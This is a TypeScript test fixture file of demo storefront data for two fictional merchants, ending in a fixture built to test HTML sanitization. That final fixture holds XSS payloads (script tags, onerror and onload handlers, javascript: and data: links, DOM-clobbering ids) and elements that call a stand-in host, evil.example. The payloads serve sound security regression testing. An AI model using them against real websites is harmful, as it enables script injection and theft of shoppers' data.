import type {
  PublicCollectionDetail,
  PublicCollectionPage,
  PublicProductCard,
  PublicProductPage,
  StorefrontConfigResponse,
  StorefrontPageResponse,
} from "@commerceos/api-client";

export const KITROOM_MEDIA_ID_1 = "11111111-1111-4111-8111-111111111101";
export const KITROOM_MEDIA_ID_2 = "11111111-1111-4111-8111-111111111102";
export const LOOMCRAFT_MEDIA_ID_1 = "22222222-2222-4222-8222-222222222201";

export const KITROOM_CONFIG_FIXTURE: StorefrontConfigResponse = {
  merchant: {
    slug: "kitroom",
    displayName: "Kitroom Apparel",
    legalName: "Kitroom Apparel Pvt. Ltd.",
    supportEmail: "hello@kitroom.example",
  },
  theme: {
    id: "10000000-0000-4000-8000-000000000001",
    presetCode: "EDITORIAL_DEFAULT",
    revision: 1,
    settings: {
      brandName: "Kitroom Apparel",
      accentColor: "#171717",
      onAccentColor: "#FFFFFF",
      fontPreset: "GEIST",
      layoutPreset: "EDITORIAL",
      navigation: [
        { label: "Shop", href: "/products" },
        { label: "Collections", href: "/collections" },
      ],
      footer: {
        tagline: "Performance sportswear and training essentials.",
        showPolicyLinks: true,
      },
    },
  },
  publishedPageSlugs: ["about"],
  categories: [
    { id: "cat-1", slug: "training-wear", title: "Training Wear", depth: 0, sortOrder: 0 },
  ],
  filterableAttributes: [],
};

export const LOOMCRAFT_CONFIG_FIXTURE: StorefrontConfigResponse = {
  merchant: {
    slug: "loomcraft",
    displayName: "Loomcraft Goods",
    legalName: "Loomcraft Home & Craft Pvt. Ltd.",
    supportEmail: "care@loomcraft.example",
  },
  theme: {
    id: "20000000-0000-4000-8000-000000000001",
    presetCode: "WARM_CRAFT",
    revision: 1,
    settings: {
      brandName: "Loomcraft Goods",
      accentColor: "#0F4C5C",
      onAccentColor: "#FFFFFF",
      fontPreset: "INTER",
      layoutPreset: "COMPACT_GRID",
      navigation: [
        { label: "Collections", href: "/collections" },
        { label: "Shop", href: "/products" },
      ],
      footer: {
        tagline: "Handwoven textiles, utilitarian bags, and home objects.",
        showPolicyLinks: true,
      },
    },
  },
  publishedPageSlugs: ["about"],
  categories: [
    { id: "cat-2", slug: "canvas-totes", title: "Canvas Totes", depth: 0, sortOrder: 0 },
  ],
  filterableAttributes: [],
};

export const EMPTY_MERCHANT_CONFIG_FIXTURE: StorefrontConfigResponse = {
  merchant: {
    slug: "empty-store",
    displayName: "Quiet Workshop",
  },
  theme: {
    id: "30000000-0000-4000-8000-000000000001",
    presetCode: "MINIMAL_GRID",
    revision: 1,
    settings: {
      brandName: "Quiet Workshop",
      accentColor: "#171717",
      onAccentColor: "#FFFFFF",
      fontPreset: "SYSTEM",
      layoutPreset: "EDITORIAL",
      navigation: [],
      footer: {
        tagline: "",
        showPolicyLinks: false,
      },
    },
  },
  publishedPageSlugs: [],
  categories: [],
  filterableAttributes: [],
};

export const KITROOM_HOME_PAGE_FIXTURE: StorefrontPageResponse = {
  id: "10000000-0000-4000-8000-000000000100",
  slug: "home",
  title: "Kitroom Apparel",
  seo: {
    title: "Kitroom Apparel",
    description: "Performance training wear and matchday silhouettes.",
  },
  sections: [
    {
      id: "sec-1",
      type: "ANNOUNCEMENT",
      position: 0,
      schemaVersion: 1,
      props: { text: "New seasonal arrivals now live", href: "/collections" },
    },
    {
      id: "sec-2",
      type: "HERO",
      position: 1,
      schemaVersion: 1,
      props: {
        heading: "Engineered for Matchday",
        subheading: "Lightweight technical knitwear and field staples built for movement.",
        ctaLabel: "Explore Collections",
        ctaHref: "/collections",
      },
    },
    {
      id: "sec-3",
      type: "FEATURED_COLLECTIONS",
      position: 2,
      schemaVersion: 1,
      props: { heading: "Curated Collections", maxItems: 4 },
    },
    {
      id: "sec-4",
      type: "NEW_ARRIVALS",
      position: 3,
      schemaVersion: 1,
      props: { heading: "Featured Arrivals", maxItems: 8 },
    },
    {
      id: "sec-5",
      type: "TRUST_POLICY_STRIP",
      position: 4,
      schemaVersion: 1,
      props: { items: ["Transparent INR Pricing", "Quality Verified Goods"] },
    },
    {
      id: "sec-6",
      type: "FOOTER",
      position: 5,
      schemaVersion: 1,
      props: { copyright: "Kitroom Apparel" },
    },
  ],
};

export const LOOMCRAFT_HOME_PAGE_FIXTURE: StorefrontPageResponse = {
  id: "20000000-0000-4000-8000-000000000100",
  slug: "home",
  title: "Loomcraft Goods",
  seo: {
    title: "Loomcraft Goods",
    description: "Handwoven cotton textiles and everyday carry objects.",
  },
  sections: [
    {
      id: "l-sec-1",
      type: "HERO",
      position: 0,
      schemaVersion: 1,
      props: {
        heading: "Tactile Objects for Everyday Use",
        subheading: "Natural-fiber weave totes, table linens, and small-batch home textiles.",
        ctaLabel: "Browse Collections",
        ctaHref: "/collections",
      },
    },
    {
      id: "l-sec-2",
      type: "FEATURED_COLLECTIONS",
      position: 1,
      schemaVersion: 1,
      props: { heading: "Seasonal Edit", maxItems: 4 },
    },
    {
      id: "l-sec-3",
      type: "NEW_ARRIVALS",
      position: 2,
      schemaVersion: 1,
      props: { heading: "Recent Editions", maxItems: 6 },
    },
  ],
};

export const KITROOM_COLLECTIONS_PAGE_FIXTURE: PublicCollectionPage = {
  items: [
    {
      id: "col-k-1",
      slug: "matchday-essentials",
      title: "Matchday Essentials",
      description: "Technical shirts and sideline outerwear.",
      revision: 1,
    },
    {
      id: "col-k-2",
      slug: "training-camp",
      title: "Training Camp Archive",
      description: "Breathable layers built for high-tempo sessions.",
      revision: 1,
    },
  ],
  hasMore: false,
};

export const LOOMCRAFT_COLLECTIONS_PAGE_FIXTURE: PublicCollectionPage = {
  items: [
    {
      id: "col-l-1",
      slug: "heritage-weave",
      title: "Heritage Weave",
      description: "Heavyweight loom-woven canvas carry goods and table textiles.",
      revision: 1,
    },
  ],
  hasMore: false,
};

export const PRODUCT_WITH_COMPARE_AT_FIXTURE: PublicProductCard = {
  id: "prod-k-1",
  slug: "pro-training-top",
  title: "Pro Training Knit Top",
  description: "Moisture-wicking micro-mesh layer.",
  codAllowed: true,
  minPricePaise: 199900,
  maxPricePaise: 199900,
  compareAtPaise: 249900,
  currency: "INR",
  primaryImage: {
    mediaId: KITROOM_MEDIA_ID_1,
    url: `/api/v1/storefront/media/${KITROOM_MEDIA_ID_1}`,
    altText: "Pro Training Knit Top front view",
    contentType: "image/jpeg",
    width: 800,
    height: 1000,
    sortOrder: 0,
  },
  categories: [
    { id: "cat-1", slug: "training-wear", title: "Training Wear", depth: 0, sortOrder: 0 },
  ],
};

export const PRODUCT_MISSING_IMAGE_AND_RANGE_FIXTURE: PublicProductCard = {
  id: "prod-k-2",
  slug: "pitch-warm-up-jacket",
  title:
    "Pitch Warm-Up Jacket Ultra Extended Product Title Name For Responsive Line Clamp Validation",
  description: "Weather-resistant woven outer shell.",
  codAllowed: false,
  minPricePaise: 299900,
  maxPricePaise: 349900,
  currency: "INR",
  categories: [
    { id: "cat-1", slug: "training-wear", title: "Training Wear", depth: 0, sortOrder: 0 },
  ],
};

export const LOOMCRAFT_PRODUCT_FIXTURE: PublicProductCard = {
  id: "prod-l-1",
  slug: "heavyweight-market-tote",
  title: "Heavyweight Market Tote",
  description: "18oz undyed cotton canvas tote with reinforced handles.",
  codAllowed: true,
  minPricePaise: 145000,
  maxPricePaise: 145000,
  currency: "INR",
  primaryImage: {
    mediaId: LOOMCRAFT_MEDIA_ID_1,
    url: `/api/v1/storefront/media/${LOOMCRAFT_MEDIA_ID_1}`,
    altText: "Heavyweight Market Tote in natural cotton canvas",
    contentType: "image/png",
    width: 800,
    height: 1000,
    sortOrder: 0,
  },
  categories: [
    { id: "cat-2", slug: "canvas-totes", title: "Canvas Totes", depth: 0, sortOrder: 0 },
  ],
};

export const KITROOM_PRODUCTS_PAGE_FIXTURE: PublicProductPage = {
  items: [PRODUCT_WITH_COMPARE_AT_FIXTURE, PRODUCT_MISSING_IMAGE_AND_RANGE_FIXTURE],
  hasMore: false,
};

export const LOOMCRAFT_PRODUCTS_PAGE_FIXTURE: PublicProductPage = {
  items: [LOOMCRAFT_PRODUCT_FIXTURE],
  hasMore: false,
};

export const KITROOM_COLLECTION_DETAIL_FIXTURE: PublicCollectionDetail = {
  id: "col-k-1",
  slug: "matchday-essentials",
  title: "Matchday Essentials",
  description: "Technical shirts and sideline outerwear.",
  revision: 1,
  products: [PRODUCT_WITH_COMPARE_AT_FIXTURE, PRODUCT_MISSING_IMAGE_AND_RANGE_FIXTURE],
  hasMore: false,
};

export const EMPTY_COLLECTION_DETAIL_FIXTURE: PublicCollectionDetail = {
  id: "col-k-2",
  slug: "training-camp",
  title: "Training Camp Archive",
  description: "Published seasonal collection currently awaiting restock.",
  revision: 1,
  products: [],
  hasMore: false,
};

export const KITROOM_POLICY_CONFIG_FIXTURE: StorefrontConfigResponse = {
  ...KITROOM_CONFIG_FIXTURE,
  merchant: {
    ...KITROOM_CONFIG_FIXTURE.merchant,
    legalName: "Kitroom Apparel Pvt. Ltd. (Demo)",
    supportEmail: "hello@kitroom.example",
    supportPhone: "+91-80-4000-1100",
    grievanceOfficerName: "Rohan Deshmukh (Demo Grievance Officer)",
    grievanceOfficerContact: "grievance@kitroom.example",
  },
  publishedPageSlugs: [
    "about",
    "shipping-and-delivery",
    "returns-and-refunds",
    "privacy-policy",
    "terms-and-conditions",
    "seller-information",
  ],
};

export const KITROOM_PRIVACY_PAGE_FIXTURE: StorefrontPageResponse = {
  id: "10000000-0000-4000-8000-000000000201",
  slug: "privacy-policy",
  title: "Privacy Policy",
  seo: {
    title: "Privacy Policy | Kitroom Apparel",
    description: "Fictional demonstration privacy notice for Kitroom Apparel.",
  },
  publishedAt: "2026-12-18T10:00:00Z",
  bodyText: [
    "## Data Collection Notice",
    "",
    "This fictional demonstration privacy notice explains how **Kitroom Apparel Pvt. Ltd. (Demo)** collects account, delivery, and support information solely for order fulfilment demonstration.",
    "",
    "- Account details are scoped strictly to this merchant storefront.",
    "- Shopper contact requests can be directed to [hello@kitroom.example](mailto:hello@kitroom.example).",
    "- Review [Shipping & Delivery](/pages/shipping-and-delivery) or [Returns & Refunds](/pages/returns-and-refunds).",
  ].join("\n"),
  sections: [],
};

export const LOOMCRAFT_PRIVACY_PAGE_FIXTURE: StorefrontPageResponse = {
  id: "20000000-0000-4000-8000-000000000201",
  slug: "privacy-policy",
  title: "Privacy Policy",
  seo: {
    title: "Privacy Policy | Loomcraft Goods",
    description: "Fictional demonstration privacy terms for Loomcraft Goods.",
  },
  publishedAt: "2026-12-18T11:30:00Z",
  bodyText:
    "Fictional demonstration privacy notice for Loomcraft Home & Craft Pvt. Ltd. Inquiries are handled at care@loomcraft.example.",
  sections: [],
};

export const MALICIOUS_HTML_PAGE_FIXTURE: StorefrontPageResponse = {
  id: "10000000-0000-4000-8000-000000000999",
  slug: "terms-and-conditions",
  title: "Terms & Conditions",
  seo: {
    title: "Terms & Conditions",
    description: "Sanitization security regression fixture.",
  },
  publishedAt: "2026-12-18T12:00:00Z",
  bodyText: `
    <h1>Injected Primary H1</h1>
    <p id="body" name="cookie" style="color:red" onclick="window.__xss=true">
      Read our <strong>policy terms</strong> or visit
      <a href="/collections" id="clobber-link">verified collections</a>,
      <a href="https://status.example.org/docs" ping="https://evil.example/log">external reference</a>,
      <a href="javascript:alert(1)">malicious js link</a>,
      <a href="data:text/html,<script>alert(1)</script>">data link</a>,
      and <a href="//evil.example.com/phish">protocol relative link</a>.
    </p>
    <script>window.__xssExecuted = true;</script>
    <style>body { display: none; }</style>
    <svg onload="window.__xssExecuted = true"><script>alert(1)</script><circle /></svg>
    <math><mtext><img src="x" onerror="window.__xssExecuted = true"></mtext></math>
    <iframe src="https://evil.example.com/frame"></iframe>
    <object data="https://evil.example.com/plugin.swf"></object>
    <form id="clobberForm" action="https://evil.example.com"><input name="csrf" value="stolen" /></form>
    <img src="https://evil.example.com/tracker.png" onerror="window.__xssExecuted = true" alt="Tracker" />
    <img src="/api/v1/storefront/media/${KITROOM_MEDIA_ID_1}" onerror="alert(1)" alt="Approved studio image" />
    <table>
      <caption>Return Windows</caption>
      <thead><tr><th>Category</th><th>Window</th></tr></thead>
      <tbody><tr><td>Apparel</td><td>7 Days (Demo)</td></tr></tbody>
    </table>
    <p>Unclosed <em>emphasis <img src=x onerror=alert(2)>
  `,
  sections: [],
};
